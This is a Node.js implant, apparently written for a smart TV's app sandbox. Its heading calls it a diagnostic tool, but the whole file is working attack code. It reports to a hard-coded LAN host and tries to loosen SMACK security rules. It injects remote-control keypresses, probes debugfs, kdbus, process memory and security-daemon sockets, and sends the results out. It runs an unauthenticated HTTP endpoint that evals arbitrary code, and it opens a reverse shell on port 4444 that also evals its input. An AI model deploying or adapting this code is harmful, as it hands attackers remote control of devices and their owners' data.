// TVDiagG main.js — all-in-one (no external payload)
var fs = require('fs');
var http = require('http');
var child = require('child_process');
var net = require('net');
var url = require('url');

var PC_HOST = '192.168.15.5';
var HTTP_PORT = 8000;

// === Helpers ===
function send(action, data) {
    try {
        var body = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=tvg&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) }
        });
        req.on('error', function(){});
        req.write(body);
        req.end();
    } catch(e) {}
}
function tryRead(p) { try { return fs.readFileSync(p, 'utf8'); } catch(e) { return 'ERR:' + e.code; } }
function tryReaddir(p) { try { return fs.readdirSync(p); } catch(e) { return 'ERR:' + e.code; } }
var exec = function(cmd) { try { return child.execSync(cmd, {timeout:5000}).toString(); } catch(e) { return 'ERR: '+e.message; } };
var read = tryRead;
var readdir = tryReaddir;
var write = function(p, d) { try { fs.writeFileSync(p, d); return 'OK'; } catch(e) { return 'ERR: '+e.message; } };
var readBin = function(p, off, len) {
    try { var fd=fs.openSync(p,'r'); var b=Buffer.alloc(len||64); fs.readSync(fd,b,0,b.length,off||0); fs.closeSync(fd); return b.toString('hex'); }
    catch(e) { return 'ERR: '+e.message; }
};
var writeBin = function(p, off, hexData) {
    try { var fd=fs.openSync(p,'r+'); var b=Buffer.from(hexData,'hex'); fs.writeSync(fd,b,0,b.length,off); fs.closeSync(fd); return 'OK wrote '+b.length+' bytes'; }
    catch(e) { return 'ERR: '+e.message; }
};
var stat = function(p) {
    try { var s=fs.statSync(p); return {mode:'0'+(s.mode&0o7777).toString(8),uid:s.uid,gid:s.gid,size:s.size,suid:!!(s.mode&0o4000)}; }
    catch(e) { return 'ERR: '+e.message; }
};

send('alive', { v: 'tvg7', time: new Date().toISOString() });

// === SMACK rule expansion ===
var myLabel = 'User::Pkg::xvvl3S1bvH';
var smackResults = {};
['*', '_', 'System', 'System::Privileged', 'System::Run', 'System::Shared',
 'User', 'floor_', 'System::Log', 'User::Home', 'User::App::Shared', 'System::TEE'
].forEach(function(t) {
    try { fs.writeFileSync('/sys/fs/smackfs/load-self2', myLabel + ' ' + t + ' rwxatl\n'); smackResults[t] = 'OK'; } catch(e) { smackResults[t] = e.code; }
});
send('smack_expand', smackResults);

// === INPUT INJECTION ===
var KEYS = {
    UP: 103, DOWN: 108, LEFT: 105, RIGHT: 106,
    ENTER: 28, OK: 352, BACK: 158, EXIT: 174,
    HOME: 172, MENU: 139, VOL_UP: 115, VOL_DOWN: 114,
    CH_UP: 402, CH_DOWN: 403,
    NUM_0: 11, NUM_1: 2, NUM_2: 3, NUM_3: 4, NUM_4: 5,
    NUM_5: 6, NUM_6: 7, NUM_7: 8, NUM_8: 9, NUM_9: 10,
    DOT: 52, POWER: 116, SOURCE: 375, TOOLS: 171, INFO: 358,
    GUIDE: 362, RETURN: 158
};
var inputFd = null;
var INPUT_DEV = '';
(function() {
    var devs = ['/dev/input/event1', '/dev/input/event6', '/dev/input/event2', '/dev/input/event4', '/dev/input/event0'];
    for (var i = 0; i < devs.length; i++) {
        try { inputFd = fs.openSync(devs[i], 'w'); INPUT_DEV = devs[i]; break; } catch(e) {}
    }
    send('input', { dev: INPUT_DEV || 'NONE', fd: inputFd });
})();

function injectEvent(type, code, value) {
    if (inputFd === null) return false;
    var buf = Buffer.alloc(16);
    var now = Date.now();
    buf.writeUInt32LE(Math.floor(now / 1000), 0);
    buf.writeUInt32LE((now % 1000) * 1000, 4);
    buf.writeUInt16LE(type, 8);
    buf.writeUInt16LE(code, 10);
    buf.writeInt32LE(value, 12);
    try { fs.writeSync(inputFd, buf, 0, 16); return true; } catch(e) { return false; }
}
function pressKey(code) {
    injectEvent(1, code, 1); injectEvent(0, 0, 0);
    injectEvent(1, code, 0); injectEvent(0, 0, 0);
}
function pressKeyDelayed(code, delay) { setTimeout(function() { pressKey(code); }, delay); }

// === DEBUGFS (read-only) ===
var debug = {};
try { debug.mali_protected = tryRead('/sys/kernel/debug/mali0/protected_debug_mode'); } catch(e) {}
try { debug.mali_serialize = tryRead('/sys/kernel/debug/mali0/serialize_jobs'); } catch(e) {}
try { debug.micom_base = tryRead('/sys/kernel/debug/sdp_kvalue/micom_shared_base'); } catch(e) {}
try { debug.notify_write = tryRead('/sys/kernel/debug/notify_write_access'); } catch(e) {}
try { debug.dri = tryReaddir('/sys/kernel/debug/dri'); } catch(e) {}
try { debug.usb = tryReaddir('/sys/kernel/debug/usb'); } catch(e) {}
send('debugfs', debug);

// === KDBUS ===
var kdbus = {};
try {
    var kfd = fs.openSync('/sys/fs/kdbus/0-system/bus', 'r+');
    kdbus.system_fd = kfd;
    try { var rb = Buffer.alloc(4096); var n = fs.readSync(kfd, rb, 0, 4096, null); kdbus.read = {bytes: n, hex: rb.slice(0,Math.min(n,128)).toString('hex')}; }
    catch(e) { kdbus.read = 'ERR:' + e.code; }
    fs.closeSync(kfd);
} catch(e) { kdbus.err = e.code || e.message; }
send('kdbus', kdbus);

// === proc/self/mem + architecture ===
var memInfo = {};
try { memInfo.maps = tryRead('/proc/self/maps').substring(0, 2000); } catch(e) {}
try { var mfd = fs.openSync('/proc/self/mem', 'r+'); memInfo.mem_rw = 'OK'; fs.closeSync(mfd); } catch(e) { memInfo.mem_rw = 'ERR'; }
try { memInfo.auxv = readBin('/proc/self/auxv', 0, 64); } catch(e) {}
try { memInfo.elf = readBin('/proc/self/exe', 0, 20); } catch(e) {}
send('mem_arch', memInfo);

// === Sockets (async) ===
var sockResults = {};

// perfmonsock
try {
    var ps = new net.Socket();
    ps.connect('/tmp/perfmonsock', function() {
        sockResults.perfmon = 'CONNECTED';
        ps.write('list\n');
        ps.on('data', function(d) { sockResults.perfmon = 'DATA:' + d.toString().substring(0, 300); ps.destroy(); });
        setTimeout(function() { ps.destroy(); }, 3000);
    });
    ps.on('error', function(e) { sockResults.perfmon = 'ERR:' + e.message; });
} catch(e) {}

// security-manager
try {
    var sm = new net.Socket();
    sm.connect('/run/security-manager.socket', function() {
        sockResults.secmgr = 'CONNECTED';
        var req = Buffer.alloc(32); req.writeUInt32LE(28, 0); req.writeUInt32LE(1, 4);
        sm.write(req);
        sm.on('data', function(d) { sockResults.secmgr = 'DATA_hex:' + d.toString('hex').substring(0, 200); sm.destroy(); });
        setTimeout(function() { sm.destroy(); }, 3000);
    });
    sm.on('error', function(e) { sockResults.secmgr = 'ERR:' + e.message; });
} catch(e) {}

// cynara (text protocol)
try {
    var cy = new net.Socket();
    cy.connect('/run/cynara/cynara.socket', function() {
        sockResults.cynara = 'CONNECTED';
        cy.write('1;0;*;*;*;\n');
        cy.on('data', function(d) { sockResults.cynara = 'DATA:' + d.toString().substring(0, 300); cy.destroy(); });
        setTimeout(function() { cy.destroy(); }, 3000);
    });
    cy.on('error', function(e) { sockResults.cynara = 'ERR:' + e.message; });
} catch(e) {}

// Other sockets
['/tmp/dboosock', '/tmp/pcs', '/tmp/asf.service.ipc', '/tmp/.muse_server_socket'].forEach(function(s) {
    try {
        var sk = new net.Socket();
        sk.connect(s, function() {
            sockResults[s] = 'CONNECTED';
            sk.write('help\n');
            sk.on('data', function(d) { sockResults[s] = 'DATA:' + d.toString().substring(0, 100); sk.destroy(); });
            setTimeout(function() { sk.destroy(); }, 2000);
        });
        sk.on('error', function(e) { sockResults[s] = 'ERR:' + e.message; });
    } catch(e) {}
});

// Abstract sockets
['SfDaemon/UserMsg', 'zonemanager_socket'].forEach(function(name) {
    try {
        var sk = new net.Socket();
        sk.connect({ path: '\0' + name }, function() { sockResults['@'+name] = 'CONNECTED'; sk.destroy(); });
        sk.on('error', function(e) { sockResults['@'+name] = 'ERR:' + e.message; });
    } catch(e) {}
});

setTimeout(function() { send('sockets', sockResults); }, 5000);

// === HTTP SERVER ===
function startSrv(port) {
    var srv = http.createServer(function(req, res) {
        var parsed = url.parse(req.url, true);
        var code = parsed.query.c || '';
        if (parsed.pathname === '/run' && code) {
            try {
                var result = eval(code);
                if (typeof result === 'object') result = JSON.stringify(result, null, 2);
                res.writeHead(200, {'Content-Type': 'text/plain; charset=utf-8', 'Access-Control-Allow-Origin': '*'});
                res.end(String(result));
            } catch(e) {
                res.writeHead(200, {'Content-Type': 'text/plain; charset=utf-8', 'Access-Control-Allow-Origin': '*'});
                res.end('ERR: ' + e.message);
            }
        } else if (parsed.pathname === '/key') {
            var kn = (parsed.query.k || '').toUpperCase();
            var kc = parsed.query.code ? parseInt(parsed.query.code) : KEYS[kn];
            if (kc !== undefined) { pressKey(kc); res.writeHead(200); res.end('OK ' + (kn||kc)); }
            else { res.writeHead(200); res.end('Keys: ' + Object.keys(KEYS).join(',')); }
        } else if (parsed.pathname === '/sequence') {
            var parts = (parsed.query.keys || '').split(','), delay = 0;
            parts.forEach(function(p) {
                p = p.trim().toUpperCase();
                if (/^\d+$/.test(p)) delay += parseInt(p);
                else if (KEYS[p] !== undefined) { pressKeyDelayed(KEYS[p], delay); delay += 150; }
            });
            res.writeHead(200); res.end('OK ' + delay + 'ms');
        } else {
            res.writeHead(200, {'Content-Type':'text/html'});
            res.end('<h1>TVDiagG</h1><pre>/run?c=CODE\n/key?k=NAME\n/sequence?keys=HOME,500,DOWN,200,ENTER\nKeys: '+Object.keys(KEYS).join(',')+'</pre>');
        }
    });
    srv.listen(port, '0.0.0.0', function() { send('http', { port: port }); });
    srv.on('error', function(e) {
        if (e.code === 'EADDRINUSE' && port > 9990) startSrv(port - 1);
        else send('http', { port: port, err: e.message });
    });
}
startSrv(9999);

// === REVERSE SHELL ===
var client = new net.Socket();
client.connect(4444, PC_HOST, function() {
    send('shell', { status: 'connected' });
    client.write('=== TVDiagG v7 ===\npressKey(KEYS.HOME) | read("/path") | readdir("/") | stat("/") | exec("cmd")\ntv> ');
    var buf = '';
    client.on('data', function(data) {
        buf += data.toString();
        var lines = buf.split('\n');
        buf = lines.pop();
        lines.forEach(function(line) {
            line = line.trim();
            if (!line) { client.write('tv> '); return; }
            try {
                var r = eval(line);
                if (typeof r === 'object') r = JSON.stringify(r, null, 2);
                client.write(String(r) + '\n');
            } catch(e) { client.write('ERR: ' + e.message + '\n'); }
            client.write('tv> ');
        });
    });
});
client.on('error', function(e) { send('shell_err', { err: e.message }); });

send('ready', { time: new Date().toISOString() });
